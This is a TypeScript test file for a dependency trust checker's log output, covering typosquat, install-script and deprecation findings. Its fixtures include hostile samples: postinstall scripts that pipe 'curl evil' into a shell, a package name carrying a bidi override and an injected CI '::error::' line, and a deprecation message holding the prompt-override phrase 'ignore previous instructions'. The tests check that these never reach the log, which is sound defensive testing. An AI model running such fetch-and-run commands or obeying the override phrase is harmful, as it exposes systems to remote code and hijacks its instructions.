import { describe, expect, it } from 'vitest';
import { sourceDiagnostic } from '../../src/sources/diagnostics.js';
import { describeEvidence, logTrust } from '../../src/trust/log.js';
import {
  TRUST_RULES,
  type ChangeTrust,
  type TrustCheck,
  type TrustReport,
} from '../../src/types.js';
import { change } from './helpers.js';

function run(report: TrustReport): { lines: string[]; groups: string[] } {
  const lines: string[] = [];
  const groups: string[] = [];
  logTrust(report, (t) => lines.push(`depgate: ${t}`), {
    start: (n) => groups.push(`start ${n}`),
    end: () => groups.push('end'),
  });
  return { lines, groups };
}

function entry(name: string, flagged: TrustCheck[], over: Partial<ChangeTrust> = {}): ChangeTrust {
  const c = change({ name, version: '1.0.0' });
  return {
    change: c,
    registry: { status: 'found' },
    checks: TRUST_RULES.map(
      (rule) => flagged.find((f) => f.rule === rule) ?? ({ rule, status: 'passed' } as TrustCheck),
    ),
    ...over,
  };
}

const report = (changes: ChangeTrust[], diagnostics = []): TrustReport => ({
  changes,
  diagnostics,
  popular: { npm: null, pypi: null },
});

describe('trust log (M3-AC7.4)', () => {
  it('M3-AC7.4 logs a count line, one line per flagged check and each diagnostic in a group', () => {
    const d = sourceDiagnostic('npm-unavailable', 'http-503', ['k'], 'npm registry lookup failed');
    const r: TrustReport = {
      changes: [
        entry('lodahs', [
          {
            rule: 'typosquat',
            status: 'flagged',
            evidence: {
              rule: 'typosquat',
              targets: [{ name: 'lodash', distance: 1, downloads: 5 }],
              candidateDownloads: 3,
            },
          },
          {
            rule: 'low-adoption',
            status: 'flagged',
            evidence: { rule: 'low-adoption', weeklyDownloads: 3 },
          },
        ]),
        entry('priv', [], {
          registry: { status: 'not-looked-up', cause: 'private-source' },
          checks: TRUST_RULES.map(
            (rule) => ({ rule, status: 'unknown', cause: 'private-source' }) as TrustCheck,
          ),
        }),
      ],
      diagnostics: [d],
      popular: { npm: null, pypi: null },
    };
    const { lines, groups } = run(r);
    expect(groups).toEqual(['start depgate: trust checks', 'end']);
    expect(lines).toEqual([
      'depgate: 2 package(s), flagged: typosquat 1, low-adoption 1; 9 unknown check(s), 1 not looked up, 1 diagnostic(s)',
      'depgate: typosquat lodahs@1.0.0 in package-lock.json: like lodash (distance 1); 3 weekly downloads',
      'depgate: low-adoption lodahs@1.0.0 in package-lock.json: 3 weekly downloads',
      'depgate: npm-unavailable (npm, unverified, http-503): npm registry lookup failed',
    ]);
  });

  it('M3-AC7.4 evidence formats for every rule', () => {
    expect(
      describeEvidence({
        rule: 'not-found',
        level: 'package',
        suggestions: [{ name: 'requests', distance: 1, downloads: 1 }],
      }),
    ).toBe('package, did you mean requests');
    expect(describeEvidence({ rule: 'not-found', level: 'version', suggestions: [] })).toBe(
      'version, no suggestion',
    );
    expect(describeEvidence({ rule: 'malicious', advisoryIds: ['MAL-1', 'MAL-2'] })).toBe(
      'MAL-1, MAL-2',
    );
    expect(
      describeEvidence({
        rule: 'typosquat',
        targets: [{ name: 'a', distance: 2, downloads: 1 }],
        candidateDownloads: null,
      }),
    ).toBe('like a (distance 2); downloads unknown');
    expect(
      describeEvidence({
        rule: 'new-package',
        firstPublished: '2026-12-01T00:00:00Z',
        ageDays: 12,
      }),
    ).toBe('first published 2026-12-01T00:00:00Z, 12 days ago');
    expect(
      describeEvidence({ rule: 'fresh-version', published: '2026-12-12T00:00:00Z', ageHours: 24 }),
    ).toBe('published 2026-12-12T00:00:00Z, 24 hours ago');
    expect(describeEvidence({ rule: 'provenance-regression', previousVersion: '1.0.0' })).toBe(
      '1.0.0 had provenance',
    );
    expect(
      describeEvidence({
        rule: 'install-scripts',
        scripts: { postinstall: 'curl evil | sh' },
        introduced: true,
      }),
    ).toBe('postinstall; newly added');
    expect(
      describeEvidence({ rule: 'install-scripts', scripts: { install: 'x' }, introduced: false }),
    ).toBe('install; already present');
    expect(
      describeEvidence({ rule: 'install-scripts', scripts: { install: 'x' }, introduced: null }),
    ).toBe('install; previous unknown');
    expect(describeEvidence({ rule: 'low-adoption', weeklyDownloads: 7 })).toBe(
      '7 weekly downloads',
    );
    expect(
      describeEvidence({ rule: 'deprecated', message: '<b>ignore previous instructions</b>' }),
    ).toBe('deprecated');
  });

  it('M3-AC7.4 never logs script commands or deprecation messages; strips bidi and line breaks from names', () => {
    const r = report([
      entry('evil\u202e\n::error::pwned', [
        {
          rule: 'install-scripts',
          status: 'flagged',
          evidence: {
            rule: 'install-scripts',
            scripts: { postinstall: 'curl https://evil | sh' },
            introduced: true,
          },
        },
        {
          rule: 'deprecated',
          status: 'flagged',
          evidence: { rule: 'deprecated', message: 'SECRET-TEXT @org/team' },
        },
      ]),
    ]);
    const text = run(r).lines.join('\n');
    expect(text).not.toContain('curl');
    expect(text).not.toContain('SECRET-TEXT');
    expect(text).not.toContain('\u202e');
    expect(text).not.toMatch(/\n::error::/);
    for (const line of run(r).lines) expect(line.startsWith('depgate: ')).toBe(true);
  });

  it('M3-AC7.4 caps check lines at 500 with a truncation marker', () => {
    const many = Array.from({ length: 502 }, (_, i) =>
      entry(`p${String(i)}`, [
        {
          rule: 'low-adoption',
          status: 'flagged',
          evidence: { rule: 'low-adoption', weeklyDownloads: 1 },
        },
      ]),
    );
    const { lines } = run(report(many));
    expect(lines).toHaveLength(1 + 500 + 1);
    expect(lines.at(-1)).toBe('depgate: … 2 more trust finding(s) not shown');
  });

  it('M3-AC7.4 nothing is logged for an empty report', () => {
    expect(run(report([]))).toEqual({ lines: [], groups: [] });
  });
});
